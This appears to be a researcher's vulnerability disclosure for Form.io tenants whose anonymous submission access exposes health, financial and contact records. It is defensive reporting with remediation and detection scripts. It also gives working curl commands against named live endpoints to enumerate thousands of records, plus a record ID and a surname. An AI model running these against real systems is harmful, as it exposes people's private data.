# Technical Analysis — Anonymous Submission Access in Form.io Tenant Projects

**Scope:** `*.form.io` wildcard
**Researchers:** [Pallavii5](https://github.com/Pallavii5), Palalvi
**Date:** 2026-12-13
**Classification:** Broken access control → sensitive data exposure (CWE-200 / CWE-359)
**Severity:** High — CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` = 7.5

---

## 1. What this issue is (plain terms)

Form.io lets a project owner decide who can read a form's submissions. One of the options is **“Read All”** assigned to the **Anonymous** role — meaning “anyone on the internet, without logging in, can list every submission.”

Several tenant projects chose that option on forms that collect sensitive data. As a result, a normal browser request to the form's submission URL returns the full data set. No login, no API key, no cookie.

---

## 2. What happened

1. A tenant created forms such as `checkyourhealthforcitystaffv2` and configured **Submission Access → Read All → Anonymous** (likely for a public lookup or registration flow).
2. The forms accumulated real records over time — 5,601 health-screening records on the San Francisco tenant alone.
3. Form.io's API correctly applied the configured rule: any request without a JWT is assigned the project's anonymous role, and `read_all` for that role permits listing submissions.
4. Form.io also exposes `GET /access` publicly. That document publishes every form path and its `submissionAccess` rules, so the affected forms can be discovered without guessing.
5. A single `GET /{form}/submission` therefore returns all records; `?limit`/`?skip` pages through them, and `/{form}/submission/{id}` returns individual records.

---

## 3. Form.io access model (background)

- A **project** owns roles: usually `administrator`, `authenticated`, and `anonymous` (the default role). Roles have IDs.
- A **form** has `access` (form definition) and `submissionAccess` (submission data), each an array of entries like:

  ```json
  { "type": "read_all", "roles": ["<role-id>"] }
  ```

- A request carries a JWT (`x-jwt-token`) or not. The server resolves the caller's roles; without a token it uses the project's **anonymous** role.
- For a submission request, the server checks the relevant access entry by intersecting the entry's `roles` with the caller's roles.

Simplified permission logic (from the open-source `formio` server):

```js
const typedAccess = (type) =>
  access[entity.type][type] &&
  (access[entity.type][type] === true ||
   (access[entity.type][type].length &&
    _.intersection(access[entity.type][type], access.roles).length));

const hasAllAccess = typedAccess('read_all');
```

If `read_all.roles` contains the anonymous role ID, an unauthenticated request passes.

---

## 4. Request flow

```mermaid
sequenceDiagram
    participant U as Anonymous client
    participant API as Form.io API (sfds.form.io)
    participant DB as Submission store

    U->>API: GET /checkyourhealthforcitystaffv2/submission?limit=3
    Note over U,API: no cookie, no x-jwt-token, no Authorization
    API->>API: resolve roles → ["<anonymous role id>"]
    API->>API: typedAccess("read_all") = intersection(read_all.roles, roles) ≠ ∅
    API->>DB: find({ form: <form id> }) with access filter
    DB-->>API: all submissions
    API-->>U: 200 OK [ {data:{...}}, {data:{...}}, ... ]
```

HTTP trace:

```http
GET /checkyourhealthforcitystaffv2/submission?limit=3 HTTP/1.1
Host: sfds.form.io

HTTP/1.1 200 OK
Content-Type: application/json

[ { "_id": "608326073aaba79d425bebfe", "data": { "panel2Firstname": "Guevara", ... } }, ... ]
```

---

## 5. Why `/access` matters

`GET /access` is served without authentication and returns:

```json
{
  "roles": {
    "administrator": { "_id": "...", "title": "Administrator" },
    "authenticated": { "_id": "...", "title": "Authenticated" },
    "anonymous":     { "_id": "5e6febe6392a754cb3cf954d", "title": "Anonymous", "default": true }
  },
  "forms": {
    "checkyourhealthforcitystaffv2": {
      "path": "checkyourhealthforcitystaffv2",
      "submissionAccess": [
        { "type": "read_all", "roles": ["5e6febe6392a754cb3cf954d"] },
        ...
      ]
    }
  }
}
```

This is the discovery primitive: read `/access`, find `read_all` entries containing the anonymous role, then request the form's submission endpoint.

---

## 6. Data-flow / scale

| Step | Request | Result |
|---|---|---|
| Read rules | `GET /access` | roles + every form's `submissionAccess` |
| List records | `GET /{form}/submission?limit=1000` | up to 1,000 records per page |
| Page | `?limit=1000&skip=1000` … | 5,601 records across 6 pages |
| Single record | `GET /{form}/submission/{_id}` | one full record |

The data lives in the submission documents under `.data`; nested panels/objects (e.g. `first_name_equity_applicant`, `businessSiteAddress`) are returned intact.

---

## 7. Affected projects and role IDs

| Project | Anonymous role ID | Read All rule includes it |
|---|---|---|
| `sfds.form.io` | `5e6febe6392a754cb3cf954d` | yes |
| `s9.form.io` | `5a24458eb2958800016271d1` | yes |
| `nufsmbsa.form.io` | `6070af9e8b7b915ae22012e1` | yes |
| `carelogic.form.io` | `5cf7c4c6836bafb8d6b3717b` | yes |

Total confirmed: **5,706 records** (5,601 health + 91 cannabis + 2 vaccine + 5 s9 + 4 NUFSMBSA + 3 CareLogic).

---

## 8. Reproduction (technical)

```bash
# 1) Resolve the anonymous role
curl -s https://sfds.form.io/access | jq '.roles.anonymous._id'
# "5e6febe6392a754cb3cf954d"

# 2) Verify the rule references it
curl -s https://sfds.form.io/access \
  | jq '.forms["checkyourhealthforcitystaffv2"].submissionAccess[]
        | select(.type=="read_all")'

# 3) List records (no auth)
curl -s 'https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=3' | jq .

# 4) Count (limit caps at 1000)
for s in 0 1000 2000 3000 4000 5000; do
  curl -s "https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000&skip=$s" | jq 'length'
done

# 5) Individual record
curl -s 'https://sfds.form.io/checkyourhealthforcitystaffv2/submission/608326073aaba79d425bebfe' | jq .
```

A runnable script is in [`poc.sh`](poc.sh).

---

## 9. Impact (technical)

- `GET` is unauthenticated and uncached by the application; records can be enumerated at HTTP speed.
- Pagination exposes the full collection, not just a public projection — every field in `.data`.
- The same pattern exists on multiple tenants; `/access` makes them all discoverable from one entry point.
- Data classes: employee identifiers and health clearance, applicant contact + tax/financial details, lab PI emails, user emails.

---

## 10. Remediation

### 10.1 Configuration

For each form: **Form → Access → Submissions → Read All** → replace *Anonymous* with *Authenticated* (or a specific role). Keep **Read Own** for self-service.

### 10.2 API

```bash
curl -s -H "x-jwt-token: $TOKEN" "https://sfds.form.io/form/<FORM_ID>" -o form.json
jq --arg auth "<AUTHENTICATED_ROLE_ID>" \
  '(.submissionAccess[] | select(.type=="read_all") | .roles) = [$auth]' \
  form.json > form.fixed.json
curl -s -X PUT -H "x-jwt-token: $TOKEN" -H "Content-Type: application/json" \
  "https://sfds.form.io/form/<FORM_ID>" -d @form.fixed.json
```

### 10.3 Detection script

```bash
for h in sfds s9 nufsmbsa carelogic; do
  echo "== $h"
  curl -s "https://$h.form.io/access" \
    | jq -r --argjson anon "$(curl -s https://$h.form.io/access | jq '.roles.anonymous._id')" \
      '.forms | to_entries[]
       | select(.value.submissionAccess[]? | select(.type=="read_all" and (.roles|index($anon))))
       | .value.path'
done
```

### 10.4 Verification

```bash
curl -s 'https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1'
# expect 401 Unauthorized
```

---

## 11. Evidence

- Illustrated report: [DRAFT-REPORT.md](DRAFT-REPORT.md)
- Submission report: [HACKERONE-REPORT.md](HACKERONE-REPORT.md)
- Screenshots: [`screenshots/`](screenshots/)
- Raw JSON: [`evidence/`](evidence/)
- PoC: [`poc.sh`](poc.sh)

---

## 12. Timeline

| Date | Event |
|---|---|
| 2026-12-12 | Discovery during wildcard recon |
| 2026-12-13 | Confirmed counts, captured screenshots and raw JSON |
| 2026-12-13 | Emailed to `security@form.io` (ack from Form.io Support) |
| 2026-12-13 | Technical report published |

*Researchers: Pallavii5, Palalvi · read-only GET testing under `*.form.io`.*
